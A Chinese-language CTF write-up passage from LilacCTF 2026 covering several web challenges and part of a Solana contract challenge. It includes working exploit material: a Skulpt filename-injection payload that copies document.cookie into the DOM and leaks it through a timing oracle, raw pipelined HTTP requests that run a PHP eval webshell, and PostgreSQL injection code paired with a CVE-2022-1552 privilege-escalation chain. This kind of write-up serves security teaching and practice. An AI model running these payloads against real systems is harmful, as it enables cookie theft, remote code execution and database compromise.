本地快速复查可以直接用 rg 定位关键片段。 rg -n "Sk\\.configure|onBeforeImport|importMainWithBody|jseval|api/share" web/Playground/bundle.js

#### 本地复查点

我只复查两份前端产物。 bundle.js 用来确认入口与限制。 skulpt.min.js 用来确认原语与注入点。

| 文件 |

| 关注点 |

| 结论 |

| bundle.js |

| importMainWithBody |

| code 以 stdin 形态运行 |

| bundle.js |

| onBeforeImport |

| import 白名单生效 |

| bundle.js |

| jseval |

| 经典直通点被禁用 |

| skulpt.min.js |

| getElementById 与 textContent |

| open(id) 读取 DOM |

| skulpt.min.js |

| compile 与 filename |

| filename 进入 JS 拼接 |

复查的目标不是通读源码。
而是确认两条利用链都有落点。
一条链负责把 cookie 写到 DOM。
另一条链负责把 DOM 读出来并做测时判定。

#### 为什么选 timing oracle

import 白名单会挡住常见网络库。
浏览器侧的出网也可能受限制。
timing oracle 不依赖额外网络通道。
只依赖可区分的快与慢。

代价是请求量大。
必须做采样与阈值校准。
必须过滤崩溃样本。
同时用多实例轮询抵抗抖动。

#### Skulpt 配置与能力边界

#### 代码执行位置

code 在浏览器内由 Skulpt 编译成 JS 再执行
前端产物可确认它以 stdin 形态运行而非服务端解释器
import 白名单很窄。
只包含 sys 、 math 、 json 、 textwrap 、 re 。
常见的网络与系统模块不可用。
所以 Python 层很难直接回传数据。
后面必须依赖浏览器侧的注入与测时通道。

#### JS 直通被削弱但链路未断

经典入口 jseval 被前端置空，不能直接从 Python 调 JS
skulpt.min.js 仍能看到 jsmillis 之类的桥接痕迹，说明 JS 执行链仍存在
因此正确方向是挖 Skulpt 编译产物的拼接点，而不是硬找被禁的内置名

#### JS bridge 线索

前端把 jseval 置空。
但 Skulpt 本体仍有少量桥接痕迹。
例如 jsmillis 一类的内置残留。

更关键的是 compile 与 traceback 的 filename 拼接点。
它提供了从 Python 控制到 JS 求值的通路。

#### 关键原语 DOM as file

Skulpt 浏览器模式把文件名映射为 DOM id。 open("flag").read() 等价于读取页面 #flag 的内容。
大多数节点读取 textContent 。
textarea 则读取 value 。

这让 Python 有一个稳定的读通道。
只要 JS 能把目标字符串写到 #flag 。
后续 probe 就能用 open 读回并做条件判断。

#### DOM 载体与写入策略

不同 DOM 节点在 Skulpt 读文件时走的字段不同。
为了减少差异。
我只用 div 这类节点写 textContent 。

| 载体 |

| 写入字段 |

| 读取字段 |

| 建议 |

| div |

| textContent |

| textContent |

| 推荐 |

| span |

| textContent |

| textContent |

| 可用 |

| textarea |

| value |

| value |

| 仅长文本 |

| 任意节点 |

| innerHTML |

| textContent |

| 避免 |

我全程只用 div 加 textContent。
避免 HTML 解析与转义差异。

#### 漏洞点 filename 注入

Skulpt 会把 traceback 元信息拼进生成的 JS 源码。
其中 filename 以字符串字段进入拼接。
这一拼接缺少转义。
所以 filename 可以被构造成可执行表达式。

filename 来自 compile(source, filename, mode) 。
再配合 exec 触发编译产物执行。
用 1/0 制造异常。
traceback 构造时就会执行注入段。

注入形态用 IIFE 最稳。
典型结构是 '+(function(){...})()+' 。
让 IIFE 最终返回空字符串。
避免破坏后续拼接语法。
JS 侧只做一件事。
把 cookie 中的 LilacCTF{...} 写入 DOM。

注入点在字符串拼接上下文。
所以我尽量不写语句块。
而是让注入段保持在表达式里完成。
IIFE 的返回值会被拼回字符串。
返回空字符串能让后续语法继续成立。
这能减少对周围代码结构的依赖。

构造 filename 时我只追求三件事。
先能稳定执行并且不破坏语法。
再能稳定写入 DOM。
最后才考虑把写入内容从 OK 换成 cookie。

payload 过长会明显增加崩溃概率。
因此我把逻辑拆成 bootstrap 与 probe 两段。
bootstrap 只负责把数据落到 DOM。
probe 只负责读 DOM 并做时间分支。

验证顺序也很固定。
先写入固定 OK 做盲验证。
再写入整段 cookie 确认通道。
最后再切到精确提取与二分恢复。

一直不变慢多半是注入没执行。
visited 变少多半是 payload 太长。
快慢翻转多半是过滤不严或阈值太近。

#### 触发路径

触发点用 exec(compile("1/0", fn, "exec")) 。 1/0 保证走异常路径。
traceback 构造时会触发 filename 拼接。
从而执行注入段。

exec 最终会把编译产物交给 JS 求值。
所以注入段可以直接访问 document 与 DOM。

#### 盲验证

在 bot 场景看不到 print。
所以我先做一个盲验证。

JS 写入固定 OK 到 DOM。
Python 读回 open("pwn").read() 。
条件成立就跑 delay loop。
只要 visited 样本显著变慢。
就说明注入与 DOM 读链路成立。

链路成立后再把写入内容换成 cookie 提取结果。
随后进入 timing oracle 的二分恢复。

#### 转义坑点

注入段同时经过 Python 字符串与 JSON 字符串。
再进入 Skulpt 的 filename 拼接。
最常见的问题是反斜杠数量不对。
导致引号闭合失败或正则失效。
payload 过长也会增加错位概率。

处理方式很简单。
先用最短 payload 写 OK。
确认链路成立。
再逐步扩展到写 cookie。
出现不稳定时先写整段 cookie 做排障。

#### 从 cookie 搬运到 DOM

bootstrap 在 JS 侧读取 document.cookie 。
优先提取 LilacCTF{...} 片段。
没命中就写整段 cookie 做排障。
把结果写入 DOM #flag 的 textContent。

Python 侧用 open("flag").read() 读回字符串。
后续每轮 probe 都复用这一读通道。

每次 bot 访问 share 都是新的浏览器环境。
所以每轮都要先 bootstrap 再 probe。
否则会读到空 DOM 或旧内容。

提取阶段我做了三档降级。
优先提取 LilacCTF{...} 片段。
提取失败就先写前缀附近的短串。
再不行就直接写整段 cookie 做排障。

| 写入策略 |

| 写入内容 |

| 用途 |

| 精确提取 |

| LilacCTF{...} 片段 |

| 正式抽取 |

| 前缀截取 |

| LilacCTF 起始附近短串 |

| 正则不稳时兜底 |

| 全量回显 |

| 整段 cookie |

| 注入阶段排障 |

#### timing oracle 设计

这一段的关键是把条件判定映射为可区分的耗时差。
延迟逻辑我只用纯循环。
避免依赖 sleep 与系统时间。
这样执行时间主要由循环次数决定。

脚本会先做一次校准。
测 baseline 与 delay 的中位数。
再选一个阈值区分快慢。
后续每次 probe 都按同一阈值判定。

#### 基本形式

Python 侧先读出 DOM 中的目标字符串
把判断条件映射为慢分支与快分支
慢分支执行大量空循环，快分支尽量立即返回

#### 把字符恢复变成二分

对某位置字符的序值做大小比较，将比较结果映射为快慢
通过多次比较把字符值逼近到唯一值
常用做法是按可打印范围做二分，约七次比较可确定一位字符

#### 二分恢复单字符的细化流程

先设定搜索区间 low 与 high
每轮取 mid 作为阈值，判断目标字符的序值是否小于等于 mid
若判定为真就收缩上界为 mid，否则收缩下界为 mid 加一
直到 low 等于 high，该值对应字符即为本位结果
为防止噪声翻转，单次判定做多次采样并取中位数或多数票
若出现边界抖动，对同一 mid 再测一轮并做一致性校验

#### 复杂度估算

项目 单字符二分轮数
近似数量级 约 7 到 8
影响因素 搜索字符集范围

项目 单轮采样次数
近似数量级 约 3 到 15
影响因素 噪声大小与实例稳定性

项目 单字符请求量
近似数量级 二分轮数乘采样数
影响因素 直接决定耗时

项目 全量请求量
近似数量级 字符数乘单字符请求量
影响因素 决定总用时

#### 单字符判定的稳健写法

#### 目标

避免把一次偶发抖动当作真实的快慢差异

机制 中位数
做法 对 visited 样本取中位数
价值 抗极端值

机制 多数票
做法 多次独立判定取多数
价值 抗单次翻转

机制 复测
做法 接近阈值时复测
价值 降低边界抖动

机制 最小有效样本
做法 少于 min-ok 直接重试
价值 防止 crash 污染

#### 校准输出应该长什么样

#### 参考格式

这里用示例数字表达结构，实际数值以你测得分布为准

项目 baseline 中位数
示例含义 正常 payload 的典型耗时

项目 delay 中位数
示例含义 延迟 payload 的典型耗时

项目 threshold
示例含义 用于快慢分类的阈值

#### 校准成功的直观信号

baseline 与 delay 的中位数差距明显
同一实例连续测得的 baseline 分布稳定
crashed 样本比例低且可被剔除

#### 校准与阈值选择

#### 为什么必须校准

不同实例负载不同，同一实例在不同时段也会波动
快慢阈值不能写死，需要按实时分布自适应

#### 典型校准流程

先测一组 baseline 样本取中位数
再测一组 delay 样本取中位数
选择阈值使两者分布能明显分离

#### 阈值选择对照

选法 阈值靠近 baseline
稳定性 中
速度 快
适用场景 实例非常稳定时

选法 阈值取两者中点
稳定性 高
速度 中
适用场景 大多数情况下推荐

选法 阈值靠近 delay
稳定性 最高
速度 慢
适用场景 噪声极大时兜底

#### 样本过滤与抗崩溃

#### 只采纳 visited

crashed 样本往往更快，会把快分支判定严重污染
超时样本既可能是慢分支也可能是网络问题，不应直接参与判定

#### 最小有效样本数

单次判定需要至少若干个 visited 样本
若不足则进入额外批次重试，或切换实例

#### 多实例轮询策略

把多个实例当作池子
每轮探测从池子里选当前最稳定的实例
一旦 crash 比例升高就暂时降权或跳过

#### 自动化脚本实现要点

#### 脚本职责分解

发送请求并计时，内部调用 curl
从响应中解析 HTTP 状态码与 body
把样本分为 visited 与 crashed
提供 baseline 测量与阈值校准
提供对单个 probe 的重复采样与中位数判定
提供按位置逐字符二分恢复

#### 关键函数与职责

组件 _run_curl
作用 执行 curl 并计时
备注 解析第一行状态码并提取 body

组件 _post_share
作用 对 /api/share 发请求
备注 拼接 base 与路径

组件 _median
作用 取中位数
备注 用于抗噪

组件 classify_delay
作用 判定快慢
备注 只基于 visited 样本

组件 calibrate_oracle
作用 自动校准阈值
备注 测 baseline 与 delay 的中位数

组件 _bootstrap_js_flag_prelude
作用 注入 JS 并写入 DOM
备注 可选把整段 cookie 写入便于排障

组件 code_probe 系列
作用 探测变量与属性
备注 用于 recon 与定位目标表达式

组件 extract_string_via_timing
作用 抽取表达式字符串
备注 对字符序值做二分恢复

#### 参数选择经验

delay iters 要看快慢差值，不看主观感觉
samples 越大越稳但越慢，建议先小后大
max time 要覆盖慢分支上限，避免误判为超时
sleep 间隔用于削峰，防止连续请求带来漂移

#### 代码结构导读

#### 目标

不靠记忆参数，而是理解脚本如何把盲回传工程化

代码片段 OracleResult
作用 统一记录耗时与响应
读懂后能做什么 便于统计与过滤

代码片段 _run_curl
作用 发包并解析响应
读懂后能做什么 快速定位网络层问题

代码片段 classify_delay
作用 把一次测量判定为快或慢
读懂后能做什么 理解阈值为何会翻转

代码片段 calibrate_oracle
作用 自动找阈值
读懂后能做什么 理解 delay-iters 与阈值关系

代码片段 code_probe 系列
作用 生成探测 payload
读懂后能做什么 扩展 recon 能力

代码片段 extract_string_via_timing
作用 逐位二分恢复
读懂后能做什么 调整字符集与终止条件

#### 调参建议

先用 calibrate 找到能分离的阈值，再开抽取
一旦发现误判，优先调 samples 与 delay-iters
只在实例稳定后才考虑降低 samples 提速

#### 关键 payload 片段描述

#### 注入 prelude 的职责

在 JS 侧读 cookie
把匹配到的 LilacCTF{...} 片段写入 DOM 固定 id
未命中时写入整段 cookie 便于排障

#### probe 的职责

在 Python 侧读取 DOM 文本
对指定位置字符做比较并映射为快慢
以多轮比较完成单字符二分

#### sanity check 的职责

先验证前缀特征，例如 LilacCTF 与左花括号是否一致
若前缀不一致则停止抽取并回到注入与校准阶段

#### 调试节奏

我把流程分成四段，先选实例，再校准阈值，再做盲验证，最后进入抽取。
实例筛选只看 visited 占比与耗时分布，崩溃样本直接丢弃。
校准阶段用一段稳定的 delay loop 拉开快慢差值，直到中位数可分离。
盲验证阶段先比较一个已知可读字段，确认能稳定变慢，再开始读 cookie。
抽取阶段用逐位二分恢复字符串，必要时多实例轮询抵抗抖动与偶发崩溃。

#### 脚本参数与模式

脚本最关键的参数是实例列表与采样策略。

| 参数 |

| 作用 |

| 建议 |

| --base-url |

| 实例池 |

| 多实例轮询 |

| --samples |

| 单次判定采样数 |

| 噪声大就先加它 |

| --delay-iters |

| 拉开快慢差值 |

| 差值不够就加它 |

| --min-ok |

| 最小 visited 数 |

| 不足就重试或换实例 |

| --max-time |

| 超时止损 |

| 避免极端值污染 |

| --bootstrap-flag |

| 每轮写入 DOM |

| 建议保持开启 |

阈值默认按校准结果自动推导。
出现大量翻转再手动调大阈值。 --base-url 建议填多个实例，轮询能明显提高稳定性。 --samples 决定单次判定的采样次数，噪声大时先加 samples 再加 delay-iters。 --delay-iters 用于拉开快慢差值，差值过小会导致二分频繁翻转。 --max-time 与 --min-ok 用于止损与剔除 crash 样本，避免极端值污染阈值。 --bootstrap-flag 建议保持开启，让每轮都重写 DOM，避免依赖残留状态。
脚本的 wait calibrate probe extract autosolve 只是同一条链路的不同切片。
实战里我主要用 wait 选实例，用 calibrate 定阈值，用 extract 做全量恢复。

#### 排障思路

二分反复翻转时，优先怀疑阈值太近或 visited 样本不足。
前缀接近但错位时，多半是某一轮误判导致的分支翻转，需要复测与多数票。
visited 很少时，通常是实例负载高或 payload 触发 crash，直接换实例更省时间。
一直不变慢时，优先把注入降到写入固定 OK，再确认 DOM 读确实生效。

| 现象 |

| 更可能的原因 |

| 优先处理 |

| 一直不变慢 |

| 注入未执行或未写入 DOM |

| 先做 OK 盲验证 |

| visited 很少 |

| 实例负载高或队列拥堵 |

| 直接换实例 |

| 快慢翻转 |

| 阈值太近或样本不足 |

| 增大 delay-iters 或 samples |

| 前缀错位 |

| 某一位误判导致级联偏移 |

| 回退并复测该位 |

| 读到空 DOM |

| 忘了每轮 bootstrap |

| 保证每轮先写再读 |

#### 可选提速思路

先恢复固定前缀。
确认 LilacCTF{ 结构无误。
再把搜索范围限制在可打印字符集。
这样单字符二分轮数更少。
也更不容易被噪声误判。

如果只关心提交格式。
可以把终止条件设为右花括号。
命中后立刻停止。
避免在尾部浪费采样。

对高噪实例直接跳过更省时间。
不要在一个抖动实例上把 samples 拉到极大。
优先在实例池里选分布更稳定的那一个。

核心 exp 分两段。
bootstrap prelude 用 filename 注入在 JS 侧把 cookie 写到 DOM。
probe 负责读取 open("flag").read() 并触发 delay loop。
外层再用 curl 测时把快慢变成可判定的布尔值。

脚本里我保持两个原则。
每轮都先 bootstrap。
每次判定都只统计 visited 的中位数。

脚本里 bootstrap 与 probe 组合的关键片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 35 36 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33

34

35

36
```

| def make_delay_loop ( iterations : int ) -> str : return f "for _ in range( { iterations } ): pass" def wrap_try ( body : str ) -> str : ind = " \n " . join (( " " + line ) if line . strip () else line for line in body . splitlines ()) return f "try: \n { ind } \n except: \n pass \n " def bootstrap_js_flag_prelude () -> str : js_filename_payload = ( "'+(function(){" "var c=document.cookie;" "var m=/LilacCTF \\\\ ? \\ {[^}]* \\ }/.exec(c);" "var txt=m?m[0]:c;" "var e=document.getElementById( \" flag \" );" "if(!e){e=document.createElement( \" div \" );e.id= \" flag \" ;document.body.appendChild(e);}" "e.textContent=txt;" "return \"\" ;" "})()+'" ) return ( f "fn = { js_filename_payload !r} \n " "try: \n " " exec(compile('1/0', fn, 'exec')) \n " "except: \n " " pass \n " ) def code_probe_str_ord_le ( expr : str , index : int , value : int , delay_iters : int ) -> str : body = ( f "s = { expr } \n " f "if isinstance(s, str) and len(s) > { index } and ord(s[ { index } ]) <= { value } : \n " f " { make_delay_loop ( delay_iters ) } \n " ) return wrap_try ( body ) payload = bootstrap_js_flag_prelude () + code_probe_str_ord_le ( \ "open('flag').read() \" , idx, mid, N) |

```
def
 
make_delay_loop
(
iterations
:
 
int
)
 
->
 
str
:

 
return
 
f
"for _ in range(
{
iterations
}
): pass"

def
 
wrap_try
(
body
:
 
str
)
 
->
 
str
:

 
ind
 
=
 
"
\n
"
.
join
((
" "
 
+
 
line
)
 
if
 
line
.
strip
()
 
else
 
line
 
for
 
line
 
in
 
body
.
splitlines
())

 
return
 
f
"try:
\n
{
ind
}
\n
except:
\n
 pass
\n
"

def
 
bootstrap_js_flag_prelude
()
 
->
 
str
:

 
js_filename_payload
 
=
 
(

 
"'+(function(){"

 
"var c=document.cookie;"

 
"var m=/LilacCTF
\\\\
?
\\
{[^}]*
\\
}/.exec(c);"

 
"var txt=m?m[0]:c;"

 
"var e=document.getElementById(
\"
flag
\"
);"

 
"if(!e){e=document.createElement(
\"
div
\"
);e.id=
\"
flag
\"
;document.body.appendChild(e);}"

 
"e.textContent=txt;"

 
"return 
\"\"
;"

 
"})()+'"

 
)

 
return
 
(

 
f
"fn = 
{
js_filename_payload
!r}
\n
"

 
"try:
\n
"

 
" exec(compile('1/0', fn, 'exec'))
\n
"

 
"except:
\n
"

 
" pass
\n
"

 
)

def
 
code_probe_str_ord_le
(
expr
:
 
str
,
 
index
:
 
int
,
 
value
:
 
int
,
 
delay_iters
:
 
int
)
 
->
 
str
:

 
body
 
=
 
(

 
f
"s = 
{
expr
}
\n
"

 
f
"if isinstance(s, str) and len(s) > 
{
index
}
 and ord(s[
{
index
}
]) <= 
{
value
}
:
\n
"

 
f
" 
{
make_delay_loop
(
delay_iters
)
}
\n
"

 
)

 
return
 
wrap_try
(
body
)

payload
 
=
 
bootstrap_js_flag_prelude
()
 
+
 
code_probe_str_ord_le
(
\
"open('flag').read()
\"
, idx, mid, N)
```

来源： web/Playground/Playground.md 、 web/Playground/solve_playground.py 、 web/Playground/bundle.js 、 web/Playground/skulpt.min.js

### keep

题目概览：利用 PHP 开发服务器在同一 TCP 连接内的 HTTP pipeline 解析错配。第一段用于把 PHP 文件按文本回显，从而泄露源码与隐藏文件名。第二段用于让备份 webshell 进入 PHP 解释器，从而执行 $_POST 参数读取 flag。

#### 利用链拆解

这题有两次 pipeline。

#### 两段 pipeline 的分工

| 阶段 |

| pipeline 请求组合 |

| 关键输出 |

| 用途 |

| 源码泄露 |

| GET /index.php 加 GET 静态扩展名 |

| index.php 源码文本 |

| 拿到隐藏备份文件名 |

| 触发执行 |

| GET .php.bak 加 POST .php |

| 命令执行回显 |

| 执行 webshell 读文件 |

#### 源码泄露拿到隐藏文件名

同连接发送两条 GET。第二条使用静态扩展名，例如 .txt ，常见表现是响应头出现 Content-Type: text/plain ，从而把第一条请求对应的 PHP 按源码回显。

exp 核心片段

| 1 2 3 4 5 6 7 |

```
1

2

3

4

5

6

7
```

| GET /index.php HTTP/1.1 Host: HOST:PORT Connection: keep-alive GET /Kawakaze.txt HTTP/1.1 Host: HOST:PORT Connection: close |

```
GET /index.php HTTP/1.1

Host: HOST:PORT

Connection: keep-alive

GET /Kawakaze.txt HTTP/1.1

Host: HOST:PORT

Connection: close
```

拿到 index.php 源码后可看到注释中泄露了备份文件名 s3Cr37_f1L3.php.bak 。

#### pipeline 触发 webshell 执行

备份文件内容是 @eval($_POST["admin"]) 。单独请求它会被当作静态文本下发，不会执行。继续用同连接 pipeline，让第二条请求看起来像是正常的 .php POST，并带上 admin 参数。

要点是 Content-Length 必须严格等于 body 字节数，并禁用工具对长度的自动修正。

exp 核心片段

| 1 2 3 4 5 6 7 8 9 10 11 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11
```

| GET /s3Cr37_f1L3.php.bak HTTP/1.1 Host: HOST:PORT Connection: keep-alive POST /s3Cr37_f1L3.php HTTP/1.1 Host: HOST:PORT Content-Type: application/x-www-form-urlencoded Content-Length: 22 Connection: close admin=phpinfo(); |

```
GET /s3Cr37_f1L3.php.bak HTTP/1.1

Host: HOST:PORT

Connection: keep-alive

POST /s3Cr37_f1L3.php HTTP/1.1

Host: HOST:PORT

Content-Type: application/x-www-form-urlencoded

Content-Length: 22

Connection: close

admin=phpinfo();
```

把 admin 替换成读 flag 的命令即可，整理版用 LilacCTF{...} 占位。

来源： 部分writeup/LilacCTF.md 、 web/keep/solve_keep.py 、 assets/redacted/keep_1_redacted.png 、 assets/redacted/keep_2_redacted.png

### safe-sql

题目概览：登录接口存在 PostgreSQL 注入，且回显通道可控，但数据库用户权限很低，无法直接读文件。因此解题分两段，先拿稳定注入与回显，再做数据库侧提权读取 /flag 。

服务端是一个 python Web 服务。
入口点集中在登录接口，参数走 JSON。
最初通过 fuzz 把请求压到最小，再观察响应差异，
很快能确认这不是参数化查询，而是字符串拼接导致的注入面。

整体链路分三段。先把注入与回显做稳定，关键点是 username 尾部反斜杠改变引号闭合，
从而把 password 变成可控语句片段。随后利用 BRIN 索引维护与 autovacuum 的后台执行路径，
让表达式在更高权限上下文里被求值，最后把结果写入 exfil 表并通过注入回显取回。

#### 服务面与回显通道

前端是 SPA，真正可控入口在后端接口
关键接口是 /api/login ，接收 JSON 的 username 与 password
失败登录常见为 HTTP 401，成功注入常见为 HTTP 200
成功响应会包含 username 字段，脚本把它当作数据回传通道

回显上大致分三类。
正常失败一般是 HTTP 401，只返回错误提示，说明未命中注入。
注入成功更常见 HTTP 200，并把 username 字段带回，等价于稳定回传通道。
若触发应用侧过滤，会出现 No hacker 等提示，这时需要换写法与转义策略。

#### 注入点与稳定回显

接口接收 JSON 的 username 与 password
后端拼接 SQL 时使用了 Postgres 的 E 字符串转义，username 尾部的反斜杠会改变引号闭合方式
通过让 username 以单个反斜杠结尾，可以把 password 变成可控的堆叠 SQL 片段
稳定回显的关键是保证最后一条语句返回一行一列，并把该列塞回响应 JSON 的 username 字段 web/safe-sql/solve.py 用 coalesce 与显式转成 text 的方式避免类型不一致导致回显不稳定

这个注入面最像一类边界错位问题。
username 的 closing quote 被反斜杠吃掉后，
后续语句片段会被拼进同一个 string constant 的解析过程。
于是 password 中的内容反而出现在 SQL 语法层，
可以做 union select 与堆叠语句。

初期确认数据库类型时，优先做无副作用的探测。
例如回显 version 与 current_user，
再回显当前 schema 与常见对象列表。
这些信息足够判断你是否处在低权账户，
也能确认版本是否落在可利用区间。

#### 转义与稳定性

浏览器到后端传输的是 JSON 字符串，反斜杠在 JSON 与 SQL 两层都会被解释。
手工调试时最容易错在反斜杠数量不对，从而无法稳定打断 E 字符串语义。 web/safe-sql/solve.py 把这层细节封装成固定模板，避免人工误差并让语句栈更稳定。
如果回显忽快忽慢，先把注入缩到只做版本探测，确认基础链路稳定后再上复杂语句。

#### 规避过滤与脚本化技巧

注入语句中尽量避免直接出现引号与危险关键字，部分 payload 会触发应用层拦截
使用 Postgres 的 dollar quote 构造字符串字面量，能绕过大部分对单引号的限制
先在 public schema 创建一个执行包装函数，把复杂 DDL 作为字符串传入并在数据库端 EXECUTE，进一步降低注入语句表面特征

#### 回显稳定性的工程化要点

堆叠注入里每条语句的成功与否都会影响最终响应
最末尾必须是单行单列 select，避免 JSON 解析与字段填充被打断
复杂逻辑应尽量下沉到数据库端函数里，再由注入只触发函数调用 web/safe-sql/solve.py 的设计目标是把不稳定因素收敛到可重试的函数返回值上

#### 把错误变成信息的工程化做法

包装函数把 SQLERRM 作为字符串返回，等价于一个可控的报错回显通道
这样做的收益是可以高频迭代，不会因为一条语法错误就把接口打挂
同时也能把权限拒绝与对象缺失区分开，减少盲试次数

#### 快速 recon 的重点项

我先把注入缩到只读查询，确保 username 回显稳定。
优先回显 PostgreSQL 版本与当前用户，确认是否为低权账户与目标版本段。
随后枚举 public 下对象与视图，重点找 v_flag 一类能直接读的入口。
如果能直接读到内容就结束，提交时写成 LilacCTF{...} 。

本题多数实例直读会落空，因此需要继续确认权限边界。
pg_read_file 与 COPY 类能力会被权限拒绝，扩展与 dblink 也不可用。
large object 只能做回收通道，不能让低权用户凭空读取宿主机文件。
这时只剩维护链路这一条可扩展的路线。

在这一步我确认到两个关键信息。
一是数据库版本为 12.10，属于相对偏旧的分支。
二是当前用户是低权账户，既没有 superuser 也没有读文件权限。
因此后续重点不是继续找注入花活，而是找一个能把权限抬起来的执行面。

#### 走维护链路的原因

把副作用挂到维护任务里，才能让高权限上下文执行到用户可控函数。
一旦能读到目标文件内容，就把结果写入 exfil 表或写入 large object。
最后再通过注入回显把结果取回并按题面格式提交。

#### 包装函数族与其价值

为了让注入语句尽量短，也为了躲开 No hacker 一类过滤，
我把复杂逻辑下沉到数据库端函数，再由注入只触发函数调用。
try_sql 的职责是执行一段动态 SQL，并把 ok 或 SQLERRM 作为文本回显。
try_eval 与 try_exec 把表达式与语句分开，减少语法耦合带来的偶发失败。
try_read 用来集中尝试多个候选路径，并把失败原因统一写回。

真正的回收通道有两条。
一条是写入 exfil 表，再用 username 回显把内容取回。
另一条是写入 large object，当 exfil 写入受限时仍能回收正文。
脚本同时实现了两条通道，实战里优先用 exfil，失败再退回 large object。

文件路径我优先试 /flag ，再试 /flag.txt 与 /app/flag 。
路径差异不影响利用主线，只影响你在 payload 里要读的文件名。

#### CVE-2022-1552 链路

这题数据库用户本身很低权，所以需要借维护链路拿到更高权限的执行面。
思路是利用 BRIN 表达式索引与 autovacuum 维护路径。
在受影响版本里，维护过程可能在更高权限上下文里求值索引表达式，
从而执行到我们控制的函数体。

索引创建时会要求函数属性更保守。
因此我先用 immutable 桩函数通过创建条件。
索引建好以后再替换函数实现，把真正的 payload 挂到同一个符号名上。
触发维护时，表达式仍会调用这个函数名，于是执行到替换后的实现。

为了让触发尽量可控，需要把 autovacuum 条件压得很低。
我会把阈值与比例调到接近一次写入就能触发维护的程度。
同时把 BRIN index 的 pages_per_range 设小，
让 summarize 更频繁地走到表达式求值路径。
后续再通过一轮插入与删除制造足够的表变更，
等待 autovacuum 在后台跑起来。

这一步的体感是异步等待。
注入本身一次就能把对象建好，但权限变化不会立刻出现。
日志里常见的信号是 security restricted 一类报错，
它说明维护路径确实被触发，但当前 payload 仍被限制。
一旦能看到以更高权限用户执行的痕迹，
后续读取 /flag 就回到纯 SQL 的回收问题。

payload 的行为保持很克制。
先看 session_user 与 current_user 是否出现高权迹象，再决定是否继续尝试读文件。
读到内容就写入 exfil 表并立刻返回，避免长时间阻塞拖到服务端超时。
读不到则记录错误摘要，用来区分权限不足与实例已修补。

触发是异步的，不可能靠一次请求立刻拿结果。
脚本会周期轮询 exfil 表的最新记录。
如果持续出现 security restricted 一类拒绝，通常意味着实例已修补，
这时继续等待没有意义，直接换实例更快。

拿到等价 superuser 以后，读取 /flag 就回到纯 SQL 问题。
最后通过注入回显把内容取回，提交写成 LilacCTF{...} 。

注入封装与 dollar quote 的关键片段如下。

| 1 2 3 4 5 6 7 8 9 |

```
1

2

3

4

5

6

7

8

9
```

| def dollar_quote ( s , tag = 'q' ): return f '$ { tag } $ { s } $ { tag } $' def exec_sql ( api_login , sql ): username = 'a \\ ' password = f ' OR 1=1; { sql } -- ' return post_json ( api_login , { 'username' : username , 'password' : password }) sql = f 'SELECT coalesce((SELECT current_user::text), { dollar_quote ( "none" ) } )' |

```
def
 
dollar_quote
(
s
,
 
tag
=
'q'
):

 
return
 
f
'$
{
tag
}
$
{
s
}
$
{
tag
}
$'

def
 
exec_sql
(
api_login
,
 
sql
):

 
username
 
=
 
'a
\\
'

 
password
 
=
 
f
' OR 1=1;
{
sql
}
-- '

 
return
 
post_json
(
api_login
,
 
{
'username'
:
 
username
,
 
'password'
:
 
password
})

sql
 
=
 
f
'SELECT coalesce((SELECT current_user::text), 
{
dollar_quote
(
"none"
)
}
)'
```

来源： web/safe-sql/LilacCTF 2026 WRITE-UP.docx 、 web/safe-sql/solve.py 、 assets/redacted/safe_sql_1_redacted.png 、 assets/redacted/safe_sql_2_redacted.png 、 assets/redacted/safe_sql_3_redacted.png 、 assets/redacted/safe_sql_4_redacted.png 、 assets/redacted/safe_sql_5_redacted.png 、 assets/redacted/safe_sql_6_redacted.png 、 assets/redacted/safe_sql_7_redacted.png 、 assets/redacted/safe_sql_8_redacted.png 、 assets/redacted/safe_sql_9_redacted.png 、 assets/redacted/safe_sql_10_redacted.png 、 assets/redacted/safe_sql_11_redacted.png

## Misc

这一组跨度较大，既有 Solana 合约题，也有 OSINT 与交互小题。整理版会把关键约束与可复现步骤写清楚，未闭环题目则明确卡点。

### Incident

这题是 Solana 合约题。
服务端会在一笔交易里执行我们提交的一组指令。
赢的条件是两个 vault 的 SPL Token 余额都归零。
初始化阶段 sol bank 的 vault 本来就是 0。
所以真正要清空的是 mint bank 的 liquidity vault。

仓库里对这题的记录更像一次排查日志。
主线不是直接贴最终 payload。
而是把哪些原语可用。
哪些原语被 runtime 拦下。
都整理成可复现的枚举与对照。

#### 关键约束

约束不复杂，但都很硬，基本决定了解题只能一条链闭环。交易只给单笔执行窗口，
不能跨交易累积状态，签名上也只允许 user 这一把钥匙，任何额外 signer 都会触发 NotEnoughSigners 。

金库 token account 的 delegate 与 close authority 都为空，
collect_bank_fees 的收益也趋近于零，所以免签转账，关户回收，慢慢扣空这些路都走不通。

#### 本地 sweep 在看什么

目录里有一份 local mode sweep 记录。
它把一批假设写成模式。
每个模式在本地沙盒跑一遍。
记录是否执行到末尾。
以及失败时的错误与日志关键词。

这些结果能快速排除大段错误方向。
如果某类原语被运行时直接拦下。
就没必要在那条路上继续堆复杂度。
反过来说。
如果某条路径能稳定通过账户约束。
才值得继续找最后一步的破口。

#### 失败路线 直接借款

最直觉的方向是 borrow。
让 admin 的仓位出现负债。
再把 liquidity vault 的 token 转走。
但无抵押时会被 risk engine 拒绝。
日志里能看到 init health check 卡住。
因此单纯 borrow 无法消耗 vault。

这一类失败的共同点是。
借款指令本身会先转账。
但随后会做一次健康检查。
没有资产就无法通过。
所以即使能让 token 发生过一次转移。
也会因为整笔交易回滚而没有净效果。

#### 失败路线 flashloan 借完不还

flashloan 阶段 borrow 会暂时跳过健康检查。
但 end_flashloan 会清理 flashloan 标记。
并重新跑一次健康检查。
因此只要 liabilities 还在。
交易会在收尾阶段失败。

这条路线想闭环。
要么在同一笔里把负债归还。
要么能让账户在收尾时看起来没有风险敞口。
仓库的多组模式尝试后。
仍然没有找到不需要 admin 签名的归还路径。

#### 失败路线 在 flashloan 中迁移仓位

另一条常见思路是。
在 flashloan 期间把仓位迁移到新账户。
让旧账户带着负债结束。
新账户带着资产脱身。
但这版程序在 flashloan 期间禁止 transfer。
会报 AccountInFlashloan 。
说明相关绕过在本版本已被补上。

#### 失败路线 收手续费或走旁路 vault

仓库也测试了 collect_bank_fees。
结果 liquidity vault 没变化。
